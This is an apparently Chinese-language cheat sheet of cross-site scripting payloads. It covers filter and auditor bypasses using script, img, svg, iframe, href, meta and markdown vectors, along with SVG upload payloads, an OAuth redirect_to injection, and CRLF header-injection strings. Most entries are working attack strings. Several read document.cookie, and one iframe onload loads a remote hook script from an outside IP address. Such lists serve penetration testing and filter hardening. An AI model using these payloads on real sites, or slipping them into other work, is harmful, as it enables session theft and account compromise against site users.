Payload
================================

弹框
---------------------------------------------------
::

    alert('我是个弹窗');
    confirm('我是个确认弹窗?');
    prompt('我是个输入框';


常用的XSS绕过payload
---------------------------------------------------
+ base:
    - ``%26%2360;/u%26%2362;``
+ alert:
    - ``<alert(1) onfocus="attributes[0].value=localName,new onfocus" autofocus tabindex=1>``
+ script:
    - ``<script/x>alert(1)</script>``
    - ``<script>alert('xss')</script>``
    - ``<script>prompt('xss')</script>``
    - ``<script>\u0061\u006c\u0065\u0072\u0074(1)</script>``
    - ``<script>alert(1)</script>``
    - ``<sCrIpT>alert(1)</sCrIpT>``
    - ``%3Cscript%3Ealert(1)%3C/script%3E``
    - ``%253Cscript%253Ealert(1)%253C/script%253E``
    - ``&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;``
    - ``&#x253C;script&#x253E;alert(1)&#x253C;/script&#x3E;``
    - ``\u003Cscript\u003Ealert(1)\u003C/script\u003E``
    - ``<SCRİPT>alert(1)</SCRİPT>``
    - ``<SCRİPT/SRC=data:,alert(1)>``
+ javascript:
    - ``javascript://%250Aalert(1)//``
    - ``javas&#99ript:1``
    - ``javascript&colon;1``
    - ``javascript&#9:1``
    - ``&#1javascript:1``
    - ``"javas%0Dcript:1"``
    - ``%00javascript:1``
+ img
    - ``<img src="x" onerror=alert(1)>``
    - ``<img src="1" onerror=location="javascript:alert(1)">``
    - ``<img src="1" onerror=location="javascript:alert%281%29">``
    - ``<img src=1 onmouseover=alert('xss')>``
    - ``<iMg src=1 oNeRrOr=alert(1)>``
    - ``<img src=1 onerror="alert(&quot;M&quot;)">``
    - ``<img src=x onmouseover="{if(1){prompt(1)}}">``
    - ``<img src=x on(mouseover)=if(event.target.tagName=='IMG')(prompt)(1)>``
    - ``<img src=x onmouseover="&#x69;&#x66;&#x28;&#x31;&#x29;&#x7B;&#x70;&#x72;&#x6F;&#x6D;&#x70;&#x74;&#x28;&#x31;&#x29;&#x7D;">``
    - ``<img src=x onmouseover="ｐｒｏｍｐｔ(1)">``
    - ``<img src=x onmouseover="(function(){prompt(1)})();">``
    - ``<img src=x onerror=javascript:new Function('document.body.style.background="red"')()>``
    - 利用内联事件绑定绕过过滤。例如：
        ::
            
            <img src=x>
            <script>
            document.querySelector('img').onmouseover = function() { prompt(1) }
            </script>
+ svg
    - ``<svg/on<script><script>load=alert(1)//</script>``
    - ``<svg onload=alert(1)>``
    - ``<svg/onload=alert(1)>``
    - ``<svg><script>alert(1)</script></svg>``
    - ``<svg><script>prompt('xss')</script></svg>``
    - ``<svg><set onbegin=alert(1)>``
    - ``<svg><set end=1 onend=alert(1)>``
    - ``<svg><a><rect width=99% height=99% /><animate attributeName=href to=javascript:alert(1)>``
    - ``<svg><a><rect width=99% height=99% /><animate attributeName=href values=javascript:alert(1)>``
    - ``<svg><a><rect width=99% height=99% /><animate attributeName=href to=0 from=javascript:alert(1)>``
    - ``<svg><use xlink:href=data:image/svg%2Bxml;base64,PHN2ZyBpZD0ieCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxuczp4bGluaz0iaHR0cDovL3d3dy53My5vcmcvMTk5OS94bGluayI%2BPGVtYmVkIHhtbG5zPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hodG1sIiBzcmM9ImphdmFzY3JpcHQ6YWxlcnQoMSkiLz48L3N2Zz4=%23x>``
    - #在chrome中起作用
        + ``<svg><set attributename=x onbegin=alert(1)>``
        + ``<svg><animate attributename=x onbegin=alert(1)>``
+ input
    - ``<input value="" onclick=alert('xss') type="text">``
    - ``<input name="name" value="" onmouseover=prompt('xss') bad="">``
    - ``<form action=javascript:alert(1)><input type=submit>``
    - ``<form><button formaction=javascript:alert(1)>M``
    - ``<form><input formaction=javascript:alert(1) type=submit value=M>``
    - ``<form><input formaction=javascript:alert(1) type=image value=M>``
    - ``<form><input formaction=javascript:alert(1) type=image src=1>``
    - ``q=<form><input value=alert(1)></form><xss oncontentvisibilityautostatechange=Function(document.forms[0].elements[0].value)() popover id=x style=display:block;content-visibility:auto>XSS</xss>``
    - ``q=<form><input value=alert?.(1)></form><xss oncontentvisibilityautostatechange=Function?.(document.forms[0].elements[0].value)() popover id=x style=display:block;content-visibility:auto>XSS</xss>````
+ iframe
    - ``<iframe src="javascript:alert('xss')"><iframe>``
    - ``<iframe src="aaa" onmouseover=alert('xss') /><iframe>``
    - ``<iframe src="javascript:prompt(`xss`)"></iframe>``
    - onload
        ::

            <iframe onload='
                var sc   = document.createElement("scr" + "ipt");
                sc.type  = "text/javascr" + "ipt";
                sc.src   = "http://1.2.3.4/js/hook.js";
                document.body.appendChild(sc);
                '
            />
    - ``<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgneHNzJyk8L3NjcmlwdD4=">``
    - ``<iframe src="data:text/html,<iframe src=javascript:alert('M')></iframe>"></iframe>``
    - ``<iframe src=data:image/png;base64,PGltZyBzcmM9MSBvbmVycm9yPWFsZXJ0KDEpPg==></iframe>``
    - ``<iframe srcdoc=<svg/o&#x6E;load&equals;alert&lpar;1)&gt;></iframe>``
    - ``<iframe src=https://baidu.com width=1366 height=768></iframe>``
    - ``<iframe src=javascript:alert(1) width=1366 height=768></iframe``
+ href
    - ``<a href="javascript:alert(1)">baidu</a>``
    - ``<a href="javascript:aaa" onmouseover="alert(/xss/)">aa</a>``
    - ``<a href=javascript:/0/,alert(%22M%22)>M</a>``
    - ``<a href=javascript:/00/,alert(%22M%22)>M</a>``
    - ``<a href=javascript:/000/,alert(%22M%22)>M</a>``
    - ``<a href=javascript:/M/,alert(%22M%22)>M</a>``
    - ``<a href="data:text/html;base64,amF2YXNjcmlwdDphbGVydCgxKQo=">``
+ meta
    - ``<meta http-equiv="refresh" content="0;url=javascript:alert(1)">``
    - ``<meta http-equiv="refresh" content="0;url=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTs8L3NjcmlwdD4=">``
    - ``<META HTTP-EQUIV="Link" Content="<http://ha.ckers.org/xss.css>; REL=stylesheet">``
+ embed
    - ``<embed id=x onfocus=alert(document.cookie) type=text/html autofocus>``
+ object
    - ``<object id=x onfocus=alert(1) type=text/html>``
+ marquee
    - ``<marquee onscroll=alert(1)>``
    - ``<mArQuEe OnScRoLl=alert(1)>``
    - ``<MaRqUeE oNsCrOlL=alert(1)>``
+ details
    - ``<details/open/ontoggle=confirm('XSS')>``
+ ``eval(String.fromCharCode(97,108,101,114,116,40,100,111,99,117,109,101,110,116,46,99,111,111,107,105,101,41))``
    适用于绕过黑名单 alert 在跨站中，String.fromCharCode 主要是使到
    一些已经被列入黑名单的关键字或语句安全通过检测，把关键字或语句转换成为 ASCII 码，
    然后再用 String.fromCharCode 还原，因为大多数的过滤系统都不会把 String.fromCharCode
    加以过滤，例如关键字 alert 被过滤掉，那就可以这么利用 alert(document.cookie)
+ 特殊事件
    - 谷歌事件 ``onpointerrawupdate=(prompt)(123)%3E``   //这个事件只针对谷歌
    - ``"onpointerover=alert(1) //``
    - ``"autofocus onfocusin=alert(1) //``
+ 数组方法动态构造
    - ``[]['\146\151\154\164\145\162']['\143\157\156\163\164\162\165\143\164\157\162']('\141\154\145\162\164\50\61\51')()`` => ``[]['filter']['constructor']('alert(1)')()``

Chrome XSS auditor bypass
---------------------------------------------------
- ``?param=https://&param=@z.exeye.io/import%20rel=import%3E``
- ``<base href=javascript:/M/><a href=,alert(1)>M</a>``
- ``<base href=javascript:/M/><iframe src=,alert(1)></iframe>``

长度限制
---------------------------------------------------
:: 

    <script>s+="l"</script>
    \...
    <script>eval(s)</script>

jquery sourceMappingURL
---------------------------------------------------
    ``</textarea><script>var a=1//@ sourceMappingURL=//xss.site</script>``

图片名
---------------------------------------------------
    ``"><img src=x onerror=alert(document.cookie)>.gif``

svg图片上传
---------------------------------------------------
::

    Content-Type: image/svg+xml
    Content-Type: text/xml

    <svg xmlns="http://www.w3.org/2000/svg">
        <script>alert(document.cookie)</script>
    </svg>

::

    <svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS')">
        <rect width="100" height="100" fill="red" />
    </svg>

::

    <svg xmlns="http://www.w3.org/2000/svg">
        <foreignObject>
            <html xmlns="http://www.w3.org/1999/xhtml">
            <body onload="alert(1)"/>
            </html>
        </foreignObject>
    </svg>


css
---------------------------------------------------
::

    <div style="background-image:url(javascript:alert(/xss/))">
    <STYLE>@import'http://ha.ckers.org/xss.css';</STYLE>


OAuth中可能存在的xss
---------------------------------------------------
+ OAuth 认证流程中，state 参数的作用通常是防止 CSRF 攻击，并可能包含一个 redirect_to 值，指示用户认证后跳转的目标地址。
+ ``"redirect_to": "test\"><script>alert(document.domain)</script>"``

markdown
---------------------------------------------------
::

    [a](javascript:prompt(document.cookie))
    [a](j    a   v   a   s   c   r   i   p   t:prompt(document.cookie))
    <&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>  
    ![a'"`onerror=prompt(document.cookie)](x)
    [notmalicious](javascript:window.onerror=alert;throw%20document.cookie)
    [a](data:text/html;base64,PHNjcmlwdD5hbGVydCgveHNzLyk8L3NjcmlwdD4=)
    ![a](data:text/html;base64,PHNjcmlwdD5hbGVydCgveHNzLyk8L3NjcmlwdD4=)

富文本-文档转换
---------------------------------------------------
+ 原理：破坏转换过程逻辑。
+ markdown转html标签
    - 转化前： ``[ hax ](http://hax//onmouseover=location='https://yourvps.com/hack.html';"`hax`zzz)``
    - 转换后： ``<a href="&lt:a href=" http:="" hax="" onmouseover="location='https://yourvps.com/hack.html';&quot:&quot;" target="_blank" rel="noopener noreferrer">``

CRLF
---------------------------------------------------

- 探测漏洞
    ::


        %0d%0aheader:header
        %0aheader:header
        %0dheader:header
        %23%0dheader:header
        %3f%0dheader:header
        /%250aheader:header
        /%25250aheader:header
        /%%0a0aheader:header
        /%3f%0dheader:header
        /%23%0dheader:header
        /%25%30aheader:header
        /%25%30%61header:header
        /%u000aheader:header

- 开放重定向

	``/www.google.com/%2f%2e%2e%0d%0aheader:header``

- CRLF-XSS

	``%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a<svg%20onload=alert(document.domain)>%0d%0a0%0d%0a/%2e%2e``

- XSS绕过

	``%2Fxxx:1%2F%0aX-XSS-Protection:0%0aContent-Type:text/html%0aContent-Length:39%0a%0a%3cscript%3ealert(document.cookie)%3c/``

- Location

	``%0d%0aContent-Type:%20text%2fhtml%0d%0aHTTP%2f1.1%20200%20OK%0d%0aContent-Type:%20text%2fhtml%0d%0a%0d%0a%3Cscript%3Ealert('XSS');%3C%2fscript%3E``
